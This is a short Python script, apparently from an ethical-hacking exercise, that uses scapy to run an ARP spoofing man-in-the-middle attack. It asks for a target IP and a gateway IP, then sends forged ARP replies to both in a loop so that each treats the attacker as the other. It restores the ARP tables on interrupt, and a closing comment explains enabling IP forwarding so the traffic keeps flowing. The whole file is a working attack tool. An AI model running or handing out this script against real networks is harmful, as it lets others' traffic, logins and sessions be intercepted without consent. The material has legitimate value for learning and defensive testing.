import scapy.all as scapy
import time

# Options for this packet -> scapy.ls(scapy.ARP)
# Set Parameters, to create ARP packet
# 1) op=2, for arp response
# 2) pdst -> target computer IP
# 3) hwdst -> MAC field, target MAC
# 4) psrc -> set source IP -> Gateways IP

def get_mac(ip):
    # Send ARP request to get the real MAC address of an IP
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=1, verbose=False)[0]
    return answered_list[0][1].hwsrc

def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    packet = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    # Send the packet
    scapy.send(packet, verbose=False)

def restore(dest_ip, src_ip):
    # Send correct ARP info to restore the ARP tables to their real state
    dest_mac = get_mac(dest_ip)
    src_mac = get_mac(src_ip)
    packet = scapy.ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=src_ip, hwsrc=src_mac)
    scapy.send(packet, count=4, verbose=False)

# Show packet information 
# print(packet.show())
# print(packet.summary())

# MiTM* Send fake response to the target and Router,
# saying that you are the Gateway and the Gateway that you are the victim

target_ip = input("[*] Enter Target IP: ")
gateway_ip = input("[*] Enter Gateway IP: ")

send_packets_count = 0
try:
    while True:
        spoof(target_ip, gateway_ip)
        spoof(gateway_ip, target_ip)
        send_packets_count = send_packets_count + 2
        print("\r[+] Packets Send: " + str(send_packets_count), end= "")
        time.sleep(2)
except KeyboardInterrupt:
    print("\n[+] Detected Ctlr + C ... Quiting\n")
    print("[+] Restoring ARP tables...")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)
    print("[+] ARP tables restored.\n")

# Enable IP forwarding
# Allow packet to flow through, without droping them
# Linux: echo 1 > /proc/sys/net/ipv4/ip_forward